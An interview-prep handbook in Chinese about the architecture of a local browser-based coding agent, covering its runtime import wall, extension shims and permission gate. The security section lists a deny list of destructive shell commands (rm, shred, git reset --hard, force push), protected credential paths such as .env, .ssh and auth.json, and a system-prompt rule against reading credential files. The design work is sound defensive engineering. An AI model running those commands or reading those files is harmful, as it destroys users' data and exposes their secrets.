# piruse 深扒手册

> 用法：第一部分背结构，第二部分练问答。
> 每个回答里的文件路径都能点开对照，讲之前把 **§2.D 权限**、**§2.G 扩展**、**§2.K 挑刺** 三节过一遍。

## 速查数据

| 项 | 值 |
| --- | --- |
| 仓库规模 | ~15,200 行 TS/TSX |
| `packages/kernel` | 7,493 行 / 69 个文件（Agent 本体） |
| `packages/protocol` | 265 行（跨层合同） |
| `apps/web/ui` | 6,699 行（其中 Analyse 看板 4,078 行） |
| `apps/web/host.ts` + CLI | 714 行 |
| 测试 | 5 个文件 / 376 行 |
| 运行时依赖 | 只有 `@earendil-works/pi-agent-core` 和 `pi-ai` 是重的，其余是 React + Vite + ECharts + ws |
| 循环本体 | 不自己写，用 pi 的 `AgentHarness`，用 `runtime/` 墙隔离 |

---

# 第一部分 · 如何介绍本项目

## 0 · 电梯版（30 秒，被问"介绍一下你最近做的项目"）

> 我做了一个本机跑的个人 coding agent，叫 piruse。
> 它跟我自己用的另一个开源 agent 共享同一份配置和密钥目录，但我把它的 TUI 换成了浏览器界面，重点是**做了三层隔离**：浏览器只拿到一个投影出来的 `ViewState`，碰不到 agent 内核；只有 `runtime/` 一个目录能 import 底层 agent 库，我写了个脚本在 CI 里强制这条线；模型密钥落盘是 AES-GCM 加密的，而且权限门会直接拦住 agent 去读密钥文件。
> 一万五千行左右，kernel 七千五，剩下的主要是 React 前端和一个纯本地解析会话日志的用量看板。

**为什么这样开场**：30 秒里给三个抓手——**是什么**（本机 coding agent）、**最硬的设计**（三层隔离 + 加密 + 权限门）、**规模**。不要从"我用了 React 和 WebSocket"开始讲。

## 1 · 一分钟版（对方说"详细讲讲"）

> piruse 是一个本机 coding agent，对话、工具调用、会话和模型全部跑在本机，**浏览器只负责渲染**。
>
> 它分成三块：
> - `packages/kernel` 是 agent 本体，负责组装模型、会话、技能、扩展、工具，然后交给一个叫 `Operator` 的门面；
> - `packages/protocol` 是跨层合同，定义了前端能看到的 `ViewState` 和它能发的命令，里面**一个内核类型都没有**；
> - `apps/` 是宿主，CLI 跑一轮就退出，Web 起一个只绑 `127.0.0.1` 的本地窗口。
>
> 有三个我觉得值得说的设计：
> 第一，**runtime 墙**。底层 agent 循环不是我写的，我用一个 `runtime/` 目录把它封起来，只有那个目录里的一个文件能 import 它，然后用一个 Node 脚本在 `npm run typecheck` 里强制检查。以后换循环实现，只动这一层。
> 第二，**端到端的权限模型**。三档权限：只读、审核、允许。判断不只看工具名，还自己写了个 shell 解析器，能从一条 bash 命令里拆出命令前缀、重定向目标、读取目标，再和"工作区外 / 受保护路径"两个路径作用域做交叉，最后得出一个"为什么需要批准"的理由。批准还能按会话、按命令前缀、按路径三种粒度记住。
> 第三，**加密和防读**。密钥是用 AES-256-GCM 加密后写进 `auth.json` 的，主密钥放在另一个目录；同时权限门把 `auth.json`、`.env`、`.ssh`、`.git` 这些设成受保护路径，agent 连读都读不到。
>
> 另外还有一个 Analyse 看板，不埋点、不建数仓，直接把本机会话的 jsonl 日志解析成用量、活动、质量几个视图。

## 2 · 三分钟版（标准回答，按"是什么 → 怎么切 → 亮点 → 边界"四段）

### 第一段：是什么（20 秒）

本机 coding agent。用户在自己电脑上开一个网页窗口，选一个项目目录，然后让它读文件、改文件、跑命令。所有东西都在本机，密钥不出本机。

### 第二段：怎么切的（60 秒）

> 整个仓库按"谁能碰谁"切，不是按功能切。

```
packages/protocol/     ← 浏览器唯一能看到的东西
packages/kernel/       ← Agent 本体
  runtime/             ← 唯一能 import 底层 agent 库的地方
  create-kernel.ts     ← 组装根
  assemble.ts          ← loadWorkspace + bindSession
  harness.ts           ← Operator，唯一对外门面
  session/ tools/ models/ skills/ extensions/ packages/ prompt/ compaction/ profile/
apps/
  cli/                 ← 命令行，跑一轮退出
  web/                 ← host（唯一持有内核的进程）+ ui（纯 React）
```

四条切分原则，README 里有写：

1. **墙在 runtime**——apps 和 kernel 其他目录都不直接碰底层库。
2. **组装和运行分开**——组装在 `create-kernel.ts` 和 `assemble.ts`，运行在 `harness.ts`。Operator 不再负责发现模块，只操作已经装上的东西。
3. **同级模块各改各的**——换会话存储只动 `session/`，加工具只动 `tools/builtin/`，换默认模型只动 `models/`。
4. **边界不干净的地方先留空位**——`memory/`、`tools/mcp/`、`loop.ts` 都是空目录或空文件，标明还没接，避免以后从 Operator 里往外拆第二次。

### 第三段：三个亮点（60 秒）

**亮点一：runtime 墙是可执行的，不是口头约定。**
[scripts/check-pi-imports.mjs](scripts/check-pi-imports.mjs) 会遍历 `packages/` 和 `apps/` 下所有 TS/JS，用正则找 `@earendil-works/pi-agent-core` 的 import，只要不在 `packages/kernel/src/runtime/` 下面就退出码 1。它挂在 `npm run typecheck` 里，所以架构约束是 CI 级的。

**亮点二：权限门是自己写的一套小 DSL。**
[scope.ts](packages/kernel/src/tools/scope.ts) 里有一个手写的 shell 分词器：先按 `;` `&&` `||` `|` `&` 和换行切成 pipeline 段，再按引号规则 tokenize，然后剥掉 `env` / `timeout` / `nohup` 这类包装命令和 `FOO=bar` 这样的环境变量赋值。剥完拿第一个 token 判断命令前缀，`npm` / `git` / `cargo` 这种还往后取一个 token（所以是 `git commit` 而不是 `git`）。同时它会扫 `>` `>>` 和 `tee` 找出重定向目标，扫 `cat` / `head` / `rg` 这类读出目标。
这堆结果交给 [policy.ts](packages/kernel/src/tools/policy.ts) 的 `inspectToolCall`，和路径作用域交叉后产出一个 verdict：`mutate` / `execute` / `dangerous` / `outside` / `protected`，外加"这条批准能记住到什么粒度"。危险命令是一张正则表——`rm`、`git reset --hard`、`git push -f`、`find -delete` 这些，命中了不给记住，每次都要问。

**亮点三：第三方 TUI 扩展能在 Web 里跑。**
底层 agent 的扩展生态是给终端写的，扩展里会 `import` TUI 库。我用 jiti 的 `virtualModules` 把这些模块名重定向到我写的 shim：TUI 的 `Box` / `Text` / `Markdown` 全变成空壳类，`SessionManager` 返回一个哑对象，不认识的导出统一返回一个"调用即返回自己"的 Proxy stub。这样扩展的工厂函数能跑完、能把工具和 provider 注册进来，只是界面部分静默失效。失效的能力会收集成 `unsupported` 诊断显示给用户。[shims.ts](packages/kernel/src/extensions/shims.ts) 是这块的实现。

### 第四段：边界（20 秒，主动说，别等追问）

> 这个项目有几个我自己清楚的短板：
> 一是本机单用户设计，WebSocket 没有鉴权也没有 Origin 校验，靠的是只绑回环地址；
> 二是测试只有 5 个文件 376 行，覆盖的是策略判定、日志解析、密钥存储这三块纯逻辑，端到端没有自动化测试；
> 三是记忆模块和 MCP 都还是空目录。

**为什么要主动说**：对方一定会问"你这个有什么问题"，你先说，主动权在你；等被挖出来，性质就变了。

## 3 · 深水版：讲一个设计决策讲透（对方说"挑一个你觉得最难的讲"）

**推荐讲 runtime 墙 + Operator 门面这一对，因为它是"架构约束怎么落地"的完整案例。**

> 我一开始把所有东西塞在一个 `PackageHost` 里，模型、技能、扩展、工具全在同一个对象上。问题是改技能加载会碰到扩展的代码，加一个 provider 要动会话逻辑。
>
> 后来我做了两件事。
>
> **第一件是把底层 agent 库关进一个目录。** `packages/kernel/src/runtime/pi.ts` 是整个仓库唯一 import `@earendil-works/pi-agent-core` 的文件，它做的事就是 `export *` 再导出，外加两个 subpath 导出。上层要什么类型、什么工厂，都从这里拿。下面 [engine.ts](packages/kernel/src/runtime/engine.ts) 只负责创建执行环境、jsonl 仓库和 harness 三件事，[watch.ts](packages/kernel/src/runtime/watch.ts) 只负责把 lane 事件翻译成 `ViewState` 或者 CLI 的回调。
>
> 这个墙的价值在升级路径上：底层库升版本、换调用方式，改动被限制在 `runtime/` 内部；循环本身不重写。
>
> **第二件是拆组装和运行。** [create-kernel.ts](packages/kernel/src/create-kernel.ts) 的 `bootHarness` 是组装根：解析配置里的模型、解析项目目录、开会话、加载技能和扩展、建权限门、绑定会话，然后把这一堆交给 `Operator`。但"绑定会话"这件事 boot 要做，用户切换会话、切换模型、切换项目也要做，所以抽成了 [assemble.ts](packages/kernel/src/assemble.ts) 的 `loadWorkspace` + `bindSession`，两边共用，不抄第二遍。
>
> 结果是 [harness.ts](packages/kernel/src/harness.ts) 里的 `Operator` 只操作已经装好的东西：prompt、abort、订阅、切会话、改模型、管权限、管包。它不发现任何模块。代价是它方法多，一千行——这个我不回避，它是门面不是上帝对象，因为它内部没有业务分支，全是对已装配组件的编排。

## 4 · 如果对方只给你一个亮点

按"技术含量 / 稀缺性"排序，讲这个：

**第三方扩展的兼容层**（[shims.ts](packages/kernel/src/extensions/shims.ts) + [loader.ts](packages/kernel/src/extensions/loader.ts) + [host.ts](packages/kernel/src/extensions/host.ts)）。

理由：这不是"我会用 React"或者"我会调 API"，而是**在别人的扩展生态里做宿主适配**。具体有三层：
- 用 jiti 动态加载 TS/JS 扩展，通过 `virtualModules` 把 21 个模块名（含新旧两套 scope、以及各包的 subpath 变体）重定向到 shim；
- 用 `Proxy` 兜住未知导出，保证扩展不因为 `import` 了一个我没实现的函数就崩；
- 把"注册了但跑不了"的能力（slash 命令、快捷键、`pi.ui.*`）收集成结构化诊断，而不是静默丢弃。
- 还有一个细节：`pi-subagents` 这个扩展会用子进程开子会话，我把它的 `setChildSessionFactory` 替换成自己实现的版本，用同一个 harness 在**同进程**里跑前台子会话，并且强制把它的 `async` 参数改成 `false`——[child-session.ts](packages/kernel/src/extensions/child-session.ts) 有 543 行，是仓库里第二大的文件。

---

# 第二部分 · 深扒角度（一问一答）

## A · 定位与选型

### A1 · 这个项目和 Cursor / Claude Code 有什么区别？

> 最直接的区别是**跑在哪**。Cursor 是编辑器插件，Claude Code 官方是终端，piruse 是个本机网页窗口——因为它要同时承载两件事：agent 对话，和一个基于本机会话日志的用量看板。
>
> 更本质的区别是**定位**。我不是要做产品，我是要做**宿主**：底层循环用的是 `pi-agent-core`，我不重写它；我做的是"怎么把它装起来、怎么让它在浏览器里安全地跑、怎么让它的扩展生态能在非终端环境里活下去"。
>
> 我想清楚的一件事是：**agent 的护城河不在循环里**。循环就是一个 while + 工具调用 + 压缩，谁写都差不多。真正麻烦的是外围——权限、密钥、会话持久化、扩展兼容、UI 投影。我把力气花在这。

**追问预判**："那你不是没做核心？"
> 我不这么看。循环我选择用成熟的，但**权限门的判定逻辑、shell 解析、路径作用域、扩展适配层**都是我自己写的，这些代码量占了 kernel 的一大半。而且决定"不重写循环"本身是个判断——我的取舍是：循环的正确性靠上游，宿主的正确性靠我。

### A2 · 为什么不用 LangChain / LangGraph？

> 三个原因。
> 一，它们是**编排框架**，我用的是**循环引擎**。LangGraph 擅长把多步流程画成图，但 coding agent 的形状不是图，是一个 agent 带着一堆工具反复循环到结束，图抽象在这里是负担。
> 二，**工具调用协议**。我要的是原生 tool use、流式 delta、思考块、prompt cache、多 provider 适配，这些在 `pi-ai` 里是基础设施，LangChain 里要自己接一层。
> 三，**我不想让中间层决定我的消息格式**。我的会话是 jsonl，字段格式是我和上游定的，加一层框架等于多一层要跟着升级的映射。
>
> 反过来说，如果我要做的是 RAG 或者多 agent 编排，我会考虑框架。选型要跟着形状走。

### A3 · 这个 agent 循环是你写的吗？

**这题必须诚实，而且要答得比"不是"更值钱。**

> 循环不是我写的，是 `pi-agent-core` 的 `AgentHarness`。我在 README 里写明了这一点，也写明了理由：循环已经能跑通，后面不会大动。
>
> 我做的是**宿主**：组装（`create-kernel.ts`）、会话绑定（`assemble.ts`）、门面（`harness.ts`）、权限（`hooks.ts` + `tools/`）、模型目录和密钥（`models/`）、技能和扩展（`skills/` + `extensions/` + `packages/`）、提示词和压缩阈值（`prompt/` + `compaction/`）、以及整个 Web 端。
>
> 我觉得这里体现的是**判断力**而不是能力上限：重写一个循环我能写，但要写得比上游稳需要很长时间；而宿主这一层是上游不会替我做的，因为它是产品决策。

### A4 · 那你的核心工作量在哪？

> 按代码量排：kernel 7,493 行、前端 6,699 行（其中看板 4,078 行）、宿主 714 行，测试 376 行。
>
> 按难度排，前三名是：
> 1. **扩展兼容层**（`extensions/` 1,732 行）——把终端扩展塞进 Web，还要处理它开子会话。
> 2. **权限判定**（`tools/scope.ts` + `policy.ts` 约 530 行 + `hooks.ts` 217 行）——手写 shell 解析 + 路径作用域 + 批准记忆。
> 3. **投影层**（`view.ts` + `messages.ts` + `watch.ts`）——把 lane 快照变成前端能安全渲染的东西，还要处理 rebase。

### A5 · 为什么用 Node + React，不用 Rust / Go？

> 因为**约束是生态，不是性能**。
>
> 底层 agent 库是 TypeScript 的，它的扩展生态也是 TS 的——扩展是用户写的 `.ts` 文件，我在运行时用 jiti 加载。换语言等于把整个扩展生态扔掉，那是这个项目最值钱的部分之一。
>
> 性能上，这个程序的瓶颈是**等模型返回**，不是本地计算。唯一的本地重活是 Analyse 解析会话日志，那是 IO 密集，我用了 8 并发池，够了。
>
> 反过来说，如果哪天要做跨机器的 agent 集群，我会考虑把 kernel 抽成独立服务，但不一定要换语言。

---

## B · 架构与边界

### B1 · 为什么分 protocol / kernel / apps 三层？

> 因为**信任边界在这个位置**。
>
> 浏览器是唯一一个我不能完全信任的运行环境——它是网页，它可能被 XSS，它的 localStorage 会被读到。所以 `packages/protocol` 定义了浏览器能看到什么：一个 `ViewState`，里面全是纯数据——项目列表、会话列表、模型选项、待批准项、一串 `ViewItem`（user / assistant / tool / note 四种）。**没有 Model 对象、没有 lane、没有 harness**，文件第一行注释写的就是这个。
>
> 反方向是 `ClientMessage`，26 种命令，全是 `{ type: "...", ...普通字段 }`。宿主收到后自己决定怎么调内核。
>
> 中间那层 kernel 是唯一持有真实对象的地方，它跑在一个 Node 进程里，浏览器连不上。

**追问预判**："前端的类型从哪来？"
> 从 protocol 来。UI 的 tsconfig 里配了路径别名 `@protocol/*` 指向 `packages/protocol/src`，Vite 里也配了同名 alias。UI 的 tsconfig 只 include 了 `src` 和 `packages/protocol/src`，所以它想 import kernel 也 import 不到。

### B2 · runtime 墙是什么？为什么要设？

> 一句话：**`packages/kernel/src/runtime/pi.ts` 是整个仓库唯一允许 import `@earendil-works/pi-agent-core` 的文件。**
>
> 动机是升级成本。如果这个库散落在二十个文件里 import，它改一个 API 签名我就要改二十处，而且我不知道改全了没有。收进一个目录之后，升级变成一件局部的事。
>
> 具体分工：
> - [pi.ts](packages/kernel/src/runtime/pi.ts) 只做再导出——`export *` 加上 `NodeExecutionEnv` 和 `reduceLaneSnapshot` 两个 subpath，另外导出一个 namespace 对象，用来注入给用户扩展（扩展里 `import "@earendil-works/pi-agent-core"` 拿到的就是这个）。
> - [engine.ts](packages/kernel/src/runtime/engine.ts) 三个工厂函数：建执行环境、建 jsonl 仓库、建 harness。
> - [watch.ts](packages/kernel/src/runtime/watch.ts) 只做事件翻译，把 lane 事件变成 `ViewState` 或者 CLI 的回调。
>
> 关键点：**这层不是简单 re-export，它是有职责的**。如果没有 watch.ts，`reduceLaneSnapshot` 和 `projectView` 的调用就会散到 kernel 各处。

### B3 · 怎么保证这条墙不被破坏？

> 不是靠约定，是靠脚本。[check-pi-imports.mjs](scripts/check-pi-imports.mjs) 递归遍历 `packages/` 和 `apps/` 下所有 `.ts/.tsx/.js/.mjs/.mts`，用正则 `/(?:from|import)\s*\(?\s*["']@earendil-works\/pi-agent-core(?:\/[^"']*)?["']/` 匹配，跳过 `node_modules` 和 `pisource`，只要命中且不在 `runtime/` 下面，就打印违规文件列表并 `process.exit(1)`。
>
> 它挂在 `npm run typecheck` 里，跟 `tsc --noEmit` 并列。所以本地一跑类型检查就会失败，改不动就提交不了。

**追问预判**："正则匹配 import 不可靠吧？动态 import 呢？"
> 正则确实不是 AST 分析，但正则在这里够用——因为它防的是**我自己手滑**，不是防恶意绕过。同一个人在同一个仓库里，不会用 `await import("@earendil-works/" + "pi-agent-core")` 来绕过自己的检查。
> 如果要做严格的，用 TypeScript 的 compiler API 拿 AST 找 ImportDeclaration 更准，成本是脚本复杂度上去了。这是我评估后认为不值得的精度。

### B4 · Operator 有 40 多个公开方法、1000 多行，这不就是上帝对象吗？

**这是最容易被问倒的一题，要正面接。**

> 我先承认它大——[harness.ts](packages/kernel/src/harness.ts) 1,035 行，**41 个公开方法**，算上私有方法和 getter 一共 67 个成员。但我认为它不是上帝对象，判据是**它有没有自己的业务逻辑**。
>
> 上帝对象的特征是"什么都往里塞，改任何功能都要碰它"。Operator 不是：它内部没有业务分支，每个方法都是对已装配组件的**转发或编排**。举几个：
> - `listProjects()` 调 `repo.list` 拿会话，调 `titlesFor` 拿标题，调 `projectsFromSessions` 做分组——这三件事都不发生在 Operator 里。
> - `setModel()` 校验模型存在、校验鉴权、调 `lane.setModel`、再 `clamp` 一下思考等级、最后 `syncExtensionRuntime()`——是编排，不是实现。
> - `deleteProject()` 算是逻辑最多的一个，但它的复杂度来自**级联**（会话文件、归档索引、标题索引三处都要清），不是来自判断。
>
> 它之所以方法多，是因为它是**唯一门面**：所有子系统（模型、会话、技能、扩展、权限、包管理）都通过它暴露，而不是各自开一个口给宿主。这是有意的——宿主只需要拿一个对象。
>
> 如果要拆，我会按"模型管理""包管理"拆成两个子门面挂在 Operator 下面，但**现在拆的收益低于它带来的间接层成本**。

### B5 · create-kernel 和 assemble 为什么要分开？

> 因为**组装和绑定是两个频率不同的事**。
>
> boot 时组装一次：解析模型配置、解析项目目录、开会话、加载工作区（技能 + 扩展）、建权限门。[create-kernel.ts](packages/kernel/src/create-kernel.ts) 105 行，把顺序写清楚了。
>
> 但"绑定"是高频率的：用户切会话、切模型、切项目，每次都要重新建 harness、装权限 hook、装扩展 hook、取 lane、应用当前权限模式下的工具集。这套动作在 boot 和切换时**完全一样**，所以抽成 [assemble.ts](packages/kernel/src/assemble.ts) 的 `bindSession`，107 行。
>
> 还有一个细节：`bindSession` 里有个"读回"逻辑。建完 harness 之后它会调 `lane.getModel()` 和 `lane.getThinkingLevel()` 把真实值读回来——因为会话 jsonl 里可能存了上一次的模型，读回来的值可能和你传进去的不同，这时要按读回的来，还要再 clamp 一次思考等级。这种"以持久化状态为准"的处理放在绑定层最合适。

### B6 · 那些空目录（memory/ 、tools/mcp/ 、loop.ts）是干什么的？为什么不删？

> 是**占位**，README 里专门写了这条原则。
>
> 背景是：`memory/` 和 `tools/mcp/` 现在没接，但它们**将来一定会接**，而且一定会挂在 Operator 或者组装根上。如果现在不占位，将来接的时候我要从 Operator 里往外拆一次——拆一个 1000 行的文件是有回归风险的。
>
> 先占位的好处是：位置定了，接口想清楚了（`memory/internal`、`memory/external`），接的时候只是填空。
>
> 代价是仓库里有空目录看起来不整洁。我接受这个代价，因为**它标明的信息比整洁值钱**：任何人（包括三个月后的我）打开目录就知道哪些是没做的。

---

## C · Agent 循环与运行时

### C1 · 一次 prompt 从浏览器到模型再到浏览器，完整链路是什么？

> **上行**：
> 1. 浏览器 `sendPrompt` → WebSocket 发 `{type:"prompt", text}` 到 `/ws`。
> 2. host 收到，先 `operator.rememberTitleFromPrompt(text)` 用首条消息生成标题，再 `loadMeta` + `broadcast` 让 UI 立刻看到标题。
> 3. 调 `operator.prompt(text)`。
> 4. Operator 校验有模型、有密钥，然后 `lane.prompt(text, undefined, context)`。
> 5. 底层 harness 组装这一轮的模型输入（系统提示 + 会话历史 + 压缩后的窗口），发请求。
>
> **下行**：
> 6. lane 产生事件流。`watch.ts` 的 `subscribeLaneView` 拿着 `lane.watch()` 返回的快照，每个事件过一遍 `reduceLaneSnapshot(snapshot, event)`。
> 7. 返回 `"rebase"` 说明增量算不下去了，就异步 `resnapshot` 重新拉全量；否则直接用当前快照。
> 8. 快照交给 `projectView(meta, snapshot)` 投影成 `ViewState`。
> 9. host 把 `{type:"state", state}` 推给所有连着 WebSocket 的客户端。
> 10. React `setState`，重渲染线程。
>
> 关键设计：**浏览器收到的是全量快照，不是增量补丁**。因为 agent 的 transcript 会被压缩、会被 rebase，做增量补丁容易和前端状态不一致。全量重推的代价是网络和 JSON 序列化，但在本机回环上这个代价可以忽略。

### C2 · ViewState 是怎么产生的？为什么不让前端直接读 transcript？

> 两个理由：**安全**和**稳定**。
>
> 安全上，transcript 里的 entry 是底层库的类型，里面有 Model 对象、有 provider 配置（可能含 baseUrl）、有 lane 状态。任何一样漏到浏览器都是不必要的暴露。所以 `ViewState` 是一个**白名单投影**：只有 `ViewItem` 那四种形状（[protocol/view.ts](packages/protocol/src/view.ts)）。
>
> 稳定上，投影层吸收底层的变化。底层的 message content 是 block 数组（text / thinking / toolCall / ...），前端要的是"一条 assistant 消息带正文、带思考、带 token 数"。这个映射写在 [messages.ts](packages/kernel/src/messages.ts) 的 `itemsFromMessage` 里，思考块还会处理 `redacted` 的情况——被隐藏的思考显示成"（思考已隐藏）"而不是空白。
>
> 另外投影层还做了一件事：**补齐工具调用的 args 和耗时**。toolResult 类型的消息里只有结果没有参数，所以 [view.ts](packages/kernel/src/view.ts) 维护了一个 `starts` map，遍历到 assistant 消息里的 `toolCall` block 时记下 id → {args, timestamp}，等遍历到对应的 toolResult 时把 args 和 `durationMs` 补上。前端因此能显示"这个工具跑了多久、参数是什么"。

### C3 · reduceLaneSnapshot 返回 "rebase" 是什么意思？

> 底层的事件流是增量的，正常情况下一个事件能直接增量更新到快照上。但有些情况增量算不出来——比如压缩发生了、分支切换了、事件丢了。这时它会返回 `"rebase"`，意思是"别猜了，重新拉全量"。
>
> 我的处理是异步 `watch.resnapshot(context)` 拉一份新快照，拿到后替换本地 `snapshot` 变量，再推一次 `onState`。这里有个细节：**rebase 是异步的，期间可能又来新事件**，我用的是"重拉完成才替换引用"的写法，不会出现半新半旧的快照。

### C4 · 流式是怎么做的？

> 分两条订阅通道，因为用途不同。
>
> **ViewState 通道**（`subscribeLaneView`）：给 Web UI，每个事件重新投影一次全量 ViewState 推过去。适合"状态要一致"的场景。
>
> **回调通道**（`subscribeLaneRun`）：给 CLI，只关心三件事——文本增量、工具开始、运行失败。它直接过滤事件类型：`message_update` 里掏出 `text_delta` 的 `delta` 给 `onText`；`tool_start` 给 `onTool(name, hint)`，hint 取 args 里的 `command` 或 `path`；`run_end` 且 `status === "failed"` 给 `onFail`。
>
> 为什么 CLI 不也用 ViewState？因为 CLI 是 `process.stdout.write(delta)` 直接吐字节，不需要维护状态；走 ViewState 反而要每帧序列化一遍完整对话。
>
> 前端的流式思考还有一层：`itemsFromMessage` 有个 `streaming` 参数，流式中的 assistant 消息如果只有思考块没有正文，会标一个 `thinkingStreaming: true`，UI 据此显示"正在思考"而不是"思考完了但是空的"。

### C5 · compaction（上下文压缩）怎么处理的？

> 我**只给阈值，不碰算法**。[compaction/settings.ts](packages/kernel/src/compaction/settings.ts) 就三行有效代码，把底层的 `DEFAULT_COMPACTION_SETTINGS` 透出去，在 `bindSession` 里传进 harness。切点选择、摘要生成、窗口替换全在底层。
>
> 我做的是**呈现**。压缩会在 transcript 里留下 `compaction` 类型的 entry，我把它投影成一条 `note`，文案是 `compaction · <摘要>`；分支摘要 `branch_summary` 也投影成 note。用户在对话里能看到"这里发生过一次压缩"，而不是对话莫名其妙断层了。
>
> Analyse 看板里还单独统计了每个会话的压缩次数，作为"这个会话烧了多少上下文"的代理指标。

### C6 · 多轮对话的上下文怎么组装？系统提示里放了什么？

> 系统提示在 [context/assemble.ts](packages/kernel/src/context/assemble.ts)，就一行拼接：基础提示 + 技能列表。
>
> 基础提示 [prompt/system.ts](packages/kernel/src/prompt/system.ts) 有五行左右：
> - "You are a coding agent."
> - 工作目录
> - 当前模型和思考等级
> - 可用工具清单
> - **一条硬约束**："永远不要读凭证文件（auth.json、master.key、.env、~/.pi、~/.piruse），也不要从它们推断模型或思考等级；用上面给的 Current model 和 Thinking level。"
> - "回答保持简短技术化"
>
> 注意"不要从凭证文件推断模型"这句——它和权限门是**双重保险**：提示词层面劝导，权限门层面硬拦。为什么两个都要？因为提示词可能被忽略，而权限门如果只拦不解释，模型可能会反复尝试。两条一起，模型知道自己拿不到、也知道为什么拿不到。
>
> 历史消息不在这里组装，是底层 harness 从会话 jsonl 恢复的，我只负责给系统提示函数——注意 `bindSession` 里传的是 `systemPrompt: () => ...` 一个**闭包**，因为思考等级和模型会在运行中变，系统提示要反映当前值。

---

## D · 权限与安全（对方最会深扒的一节）

### D1 · 三档权限怎么设计的？分别什么行为？

> `read` / `review` / `allow`，Web 默认 `review`，CLI 默认 `allow`（因为 CLI 不做交互批准）。
>
> 三档不是三套代码，是**两个正交的机制**：
>
> **机制一：工具集裁剪。** `activeToolNamesForMode(mode, available)` 在 `read` 模式下只留 `observe` 类的工具。工具分类是硬编码的三个集合：`observe = {read, grep, glob, ls, find}`，`mutate = {write, edit}`，其余全是 `execute`（包含 `bash`）。所以**只读模式下 bash 工具直接不存在**，不是"存在但被拦"。这比拦截更彻底——模型看不到这个工具，也就不会尝试。
>
> **机制二：逐调用判定。** `before_tool` hook 上挂 `PermissionGate.beforeTool`，对每次调用算出 verdict，决定放行 / 拦截 / 弹批准。
>
> | 模式 | observe 类 | mutate 类 | execute 类 | protected 路径 | dangerous 命令 |
> | --- | --- | --- | --- | --- | --- |
> | read | 放行 | 工具不存在 | 工具不存在 | 拦 | 拦 |
> | review | 放行 | 弹批准 | 弹批准（危险命令必弹且不可记住） | 拦 | 拦 |
> | allow | 放行 | 放行 | 放行 | 拦 | 拦 |
>
> 注意最后一列：**`allow` 模式也拦危险命令和受保护路径**。这是有意的——"允许"是允许常规操作，不是允许 `rm -rf`。

### D2 · 为什么在 before_tool 拦截，而不是在每个工具内部判断？

> 因为**工具是可能被外部扩展注册的**。
>
> 如果把权限判断写进工具实现里，那么每个第三方扩展的工具都要自己实现一遍权限，做不到，也做不对。放在 `before_tool` 这个统一入口，任何工具——不管是我写的 `read` 还是扩展注册的 `foo`——都走同一条判定。
>
> 有个细节证明了这样设计是对的：工具分类里，**未知工具一律归 `execute`**。所以一个扩展注册的新工具，在 review 模式下第一次调用一定会弹批准。这是安全的默认值——我不认识它，就按最谨慎的处理。
>
> 代价是判定只能靠**工具名 + 参数**，看不到工具内部要干什么。对于 `bash` 这种参数就是命令的没问题，但对于参数是结构化数据的工具，判定会粗。我接受这个粗度，因为细度需要工具作者配合。

### D3 · 阻塞式等待批准的 promise，用户不点怎么办？abort 了怎么办？

> [hooks.ts](packages/kernel/src/hooks.ts) 的 `wait()` 方法是核心，写得很小心：
>
> ```js
> private wait(id, toolName, args, verdict, context): Promise<boolean> {
>   return new Promise((resolve) => {
>     let done = false;
>     const finish = (allow) => {
>       if (done) return;              // 幂等：只结算一次
>       done = true;
>       context.abortSignal?.removeEventListener("abort", onAbort);  // 摘监听器
>       this.pending.delete(id);       // 从待批准表里移除
>       resolve(allow);
>     };
>     const onAbort = () => { finish(false); this.emit(); };
>     if (context.abortSignal?.aborted) { finish(false); return; }   // 已经 abort 了就别等了
>     this.pending.set(id, { id, toolName, args, verdict, resolve: finish });
>     context.abortSignal?.addEventListener("abort", onAbort, { once: true });
>     this.emit();                     // 通知 UI：有待批准项了
>   });
> }
> ```
>
> 四个要点：
> 1. **幂等**。`done` 标志保证 resolve 只发生一次——用户点批准和用户点中止可能同时到，不会双结算。
> 2. **abort 联动**。运行被中止时，所有挂着等批准的调用会被判为拒绝，不会留一个永远不 resolve 的 promise 把会话卡死。而且是在 `addEventListener` 之前先检查 `aborted`，避免"abort 发生在注册监听器之前"这个经典竞态。
> 3. **必须有 abort listener 清理**。`removeEventListener` 在 `finish` 里做，否则 abort signal 上会累积监听器。
> 4. **`emit()` 驱动 UI**。`PermissionGate` 有 listener 集合，host 在启动时注册了一个，收到通知就把 `pendingApprovals` 重新写进 meta 并广播。所以批准弹窗是推过来的，不是前端轮询的。

**追问预判**："`rejectAll` 传了个 reason 但没用到？"
> 对，`rejectAll(reason)` 里最后是 `void reason`——这是我留的接口没实现完。当前拒绝原因是写死的（"Cancelled" / "Project changed" / "Closed"），没有传到 UI 展示。**这是个已知的小瑕疵**，正确做法是把 reason 传给 `settle`，让工具结果里带上"被谁取消的"。

### D4 · "记住"三种粒度分别是什么？什么时候给哪个选项？

> `session` / `prefix` / `path`，由 `inspectToolCall` 根据 verdict 决定给哪些选项（`remember` 数组），不是所有情况都给全。
>
> - **`session`**：本次会话内，这类原因不再问。`mutate` 给这个（"这个会话里允许改文件"），`execute` 也给这个（"这个会话里允许跑命令"）。存在内存的 `grants.classes` 集合里。
> - **`prefix`**：记住的是**命令前缀**，比如批准了 `npm install`，之后 `npm install xxx` 不再问，但 `npm publish` 还会问。只有 execute 类有 prefix（因为只有命令有前缀）。同时会**落盘**到 `~/.piruse/permissions.json`（注意是 sessions 目录的**父目录**，不是会话目录里），**按 cwd 分项目存**，重启还在。
> - **`path`**：记住的是**工作区外的具体路径**。`outside` 原因才给这个。
>
> 关键约束：**`dangerous` 和 `protected` 的 `remember` 是空数组**——这两类永远不能记住，每次都要问。这是设计上的红线。
>
> 还有个机制叫 `sweepGranted`：用户点"记住"之后，`PermissionGate` 会把**当前所有待批准项**重新按新 grants 算一遍，能过的直接放行。因为模型可能一次发起了 5 个都要批准的工具调用，用户第一次点了"记住改文件"，剩下 4 个就不该再问。

### D5 · 你怎么判断一条 bash 命令危不危险？

> 两层。
>
> **第一层是正则黑名单**（[policy.ts](packages/kernel/src/tools/policy.ts) 的 `DANGEROUS_BASH`），12 条，全是不可逆的破坏操作：
> `rm`、`rmdir`、`unlink`、`shred`、`find ... -delete`、`git rm`、`git reset --hard`、`git clean`、`git checkout --`、`git restore`、`git push --force` / `-f`。
>
> **第二层是路径作用域**（[scope.ts](packages/kernel/src/tools/scope.ts)）：
> - `workspace`：在工作目录内。
> - `outside`：在工作目录外（`cat /etc/passwd`、写 `../other/file`）。
> - `protected`：命中受保护名单。
>
> 判定顺序很关键：**`dangerous` > `protected` > `outside` > 模式规则**。写文件到工作区外是 `outside`（要批准，但可以按路径记住）；读一个 `.env` 是 `protected`（直接拦，问都不问）。
>
